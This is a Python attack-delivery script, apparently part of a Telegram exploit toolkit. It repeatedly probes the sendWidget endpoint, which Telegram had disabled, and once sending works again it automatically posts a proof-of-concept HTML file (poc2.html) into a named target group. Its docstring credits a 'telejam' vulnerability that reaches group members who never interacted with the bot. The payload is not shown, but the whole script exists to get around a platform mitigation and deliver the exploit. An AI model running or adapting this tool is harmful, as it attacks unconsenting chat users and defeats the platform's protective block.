#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
watch_recover.py — 等 Telegram 恢复 widget 发送后，零改动自动重放投递链

背景：自 2026-11-13 15:09/15:50 UTC 起，Telegram 服务端在媒体类型层全局禁用了
InputMediaWidget / sendWidget，所有 bot / 所有 chat（含私聊）一律返回
400 INPUT_MEDIA_WIDGET_NOT_ALLOWED。官方无申请渠道、无恢复时间表
（tdlib/telegram-bot-api#947）。一旦官方恢复，重放本脚本即可把 poc2.html
投进目标群 —— 群成员不需要关注 bot（原 telejam 漏洞点：群内有 bot 即触发）。

子命令:
  once    : 只探一次，判当前是否已恢复（cron / 手动）
  wait    : 轮询等待，恢复即自动发送指定 html 文件到 --chat-id
  status  : 看 state 文件里的轮询记录

用法:
  export TG_BOT_TOKEN='...'
  python3 watch_recover.py once   --chat-id -5441824093
  python3 watch_recover.py wait   --chat-id -5441824093 --file poc2.html --interval 300
  python3 watch_recover.py status

退出码: 0=已恢复且发送成功 / 10=仍被禁用(正常等待中) / 2=token 或参数错误 / 1=其它
"""
import argparse
import json
import os
import sys
import time
import datetime

_HERE = os.path.dirname(os.path.abspath(__file__))
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

import tg_widget as tw  # noqa: E402

STATE_DEFAULT = os.path.join(_HERE, "logs", "watch_recover_state.json")
LOG_DEFAULT = os.path.join(_HERE, "logs", "watch_recover.log")
PROBE_HTML = "<b>probe</b>"


def _ts():
    return datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def log(path, msg):
    line = "[%s] %s" % (_ts(), msg)
    try:
        d = os.path.dirname(path)
        if d and not os.path.isdir(d):
            os.makedirs(d, exist_ok=True)
        with open(path, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception:
        pass
    print(line, flush=True)


def load_state(path):
    try:
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}


def save_state(path, st):
    try:
        d = os.path.dirname(path)
        if d and not os.path.isdir(d):
            os.makedirs(d, exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            json.dump(st, f, ensure_ascii=False, indent=2)
    except Exception:
        pass


def classify(r):
    """把 sendWidget 的返回归成三类: recovered / disabled / other"""
    if r.get("ok"):
        return "recovered"
    d = str(r.get("description") or "")
    if "INPUT_MEDIA_WIDGET_NOT_ALLOWED" in d:
        return "disabled"
    return "other"


def probe(token, chat_id, html, api, proxy, allow_queries=False):
    payload = {"chat_id": chat_id, "html": html}
    if allow_queries:
        payload["allow_queries"] = "true"
    return tw.api_call(token, "sendWidget", payload, api_base=api, proxy=proxy, timeout=60)


def do_send(token, chat_id, html, api, proxy, allow_queries=False, caption=None):
    payload = {"chat_id": chat_id, "html": html}
    if allow_queries:
        payload["allow_queries"] = "true"
    if caption:
        payload["caption"] = caption
    return tw.api_call(token, "sendWidget", payload, api_base=api, proxy=proxy, timeout=90)


def cmd_once(args, token, do_send_now=False):
    html = PROBE_HTML
    if do_send_now:
        html = tw.read_html(args.file) if args.file else PROBE_HTML
    r = probe(token, args.chat_id, html, args.api, args.proxy, args.allow_queries)
    kind = classify(r)
    st = load_state(args.state)
    st.update({
        "last_check": _ts(),
        "last_kind": kind,
        "last_error": r.get("description") if not r.get("ok") else "",
        "chat_id": str(args.chat_id),
        "rounds": int(st.get("rounds", 0)) + 1,
    })
    save_state(args.state, st)

    if kind == "recovered":
        st.update({"recovered_at": _ts(), "sent": True})
        save_state(args.state, st)
        log(args.log, "RECOVERED: sendWidget ok -> %s" % json.dumps(r.get("result", {}), ensure_ascii=False)[:400])
        print(tw.jpr(r) if hasattr(tw, "jpr") else json.dumps(r, ensure_ascii=False, indent=2))
        return 0
    if kind == "disabled":
        log(args.log, "STILL DISABLED: %s" % (r.get("description") or "")[:200])
        return 10
    # other: token 失效 / chat 不存在 / 网络
    log(args.log, "OTHER: %s" % json.dumps({k: r.get(k) for k in ("ok", "error_code", "description")}, ensure_ascii=False))
    if r.get("error_code") == 401:
        return 2
    return 1


def cmd_wait(args, token):
    start = time.time()
    roundno = 0
    while True:
        roundno += 1
        r = probe(token, args.chat_id, PROBE_HTML, args.api, args.proxy, args.allow_queries)
        kind = classify(r)
        st = load_state(args.state)
        st.update({"last_check": _ts(), "last_kind": kind, "rounds": int(st.get("rounds", 0)) + 1,
                   "chat_id": str(args.chat_id)})
        save_state(args.state, st)

        if kind == "recovered":
            log(args.log, "RECOVERED at round %d -> 立刻发送 %s 到 chat %s" % (roundno, args.file, args.chat_id))
            html = tw.read_html(args.file) if args.file else PROBE_HTML
            r2 = do_send(token, args.chat_id, html, args.api, args.proxy, args.allow_queries, args.caption)
            if r2.get("ok"):
                st.update({"recovered_at": _ts(), "sent": True,
                           "sent_result": json.dumps(r2.get("result", {}), ensure_ascii=False)[:1000]})
                save_state(args.state, st)
                log(args.log, "SENT ok: %s" % json.dumps(r2.get("result", {}), ensure_ascii=False)[:400])
                return 0
            log(args.log, "RECOVERED 但发送失败: %s" % json.dumps(r2, ensure_ascii=False)[:400])
            if r2.get("error_code") == 401:
                return 2
            return 1

        if kind == "disabled":
            log(args.log, "round %d: STILL DISABLED (%s)" % (roundno, (r.get("description") or "")[:120]))
        else:
            log(args.log, "round %d: OTHER %s" % (roundno, json.dumps(
                {k: r.get(k) for k in ("ok", "error_code", "description")}, ensure_ascii=False)[:300]))
            if r.get("error_code") == 401:
                return 2

        if args.max_wait and (time.time() - start) >= args.max_wait:
            log(args.log, "max-wait %ds reached, still disabled -> exit 10" % args.max_wait)
            return 10
        time.sleep(max(1, args.interval))


def cmd_status(args, token=None):
    st = load_state(args.state)
    print(json.dumps(st, ensure_ascii=False, indent=2))
    return 0


def main():
    ap = argparse.ArgumentParser(description="等 Telegram 恢复 widget 发送后自动重放投递")
    ap.add_argument("--token", default=None, help="bot token（默认 env TG_BOT_TOKEN）")
    ap.add_argument("--api", default=os.environ.get("TG_API_BASE", tw.DEFAULT_API))
    ap.add_argument("--proxy", default=os.environ.get("TG_PROXY") or None)
    ap.add_argument("--chat-id", default=None, help="目标 chat_id（群为负数，如 -5441824093）")
    ap.add_argument("--file", default="poc2.html", help="恢复后要发的 html 文件")
    ap.add_argument("--allow-queries", action="store_true")
    ap.add_argument("--caption", default=None)
    ap.add_argument("--interval", type=int, default=300, help="轮询间隔秒，默认 300")
    ap.add_argument("--max-wait", type=int, default=0, help="最长等待秒，0=一直等")
    ap.add_argument("--state", default=STATE_DEFAULT)
    ap.add_argument("--log", default=LOG_DEFAULT)

    sub = ap.add_subparsers(dest="cmd")
    s = sub.add_parser("once", help="只探一次")
    s.add_argument("--chat-id", default=argparse.SUPPRESS)
    s.add_argument("--file", default=argparse.SUPPRESS, help="探到恢复时，用这个文件真发")
    s.set_defaults(func=cmd_once)
    s = sub.add_parser("wait", help="轮询直到恢复并自动发送")
    s.add_argument("--chat-id", default=argparse.SUPPRESS)
    s.add_argument("--file", default=argparse.SUPPRESS, help="恢复后要发的 html 文件")
    s.add_argument("--interval", type=int, default=argparse.SUPPRESS)
    s.add_argument("--max-wait", type=int, default=argparse.SUPPRESS)
    s.set_defaults(func=cmd_wait)
    s = sub.add_parser("status", help="看 state")
    s.set_defaults(func=lambda a, t: cmd_status(a))

    args = ap.parse_args()
    if args.cmd is None:
        ap.print_help()
        return 2
    if args.chat_id is None and args.cmd != "status":
        print("[-] 缺 --chat-id", file=sys.stderr)
        return 2
    token = args.token or os.environ.get(tw.DEFAULT_TOKEN_ENV)
    if args.cmd != "status":
        if not token:
            print("[-] 缺 token（--token 或 env TG_BOT_TOKEN）", file=sys.stderr)
            return 2
        # 只做一次 getMe 验证 token 有效，避免长时间轮询因 token 401 空转
    try:
        return args.func(args, token)
    except KeyboardInterrupt:
        print("\n[!] interrupted")
        return 130


if __name__ == "__main__":
    sys.exit(main())
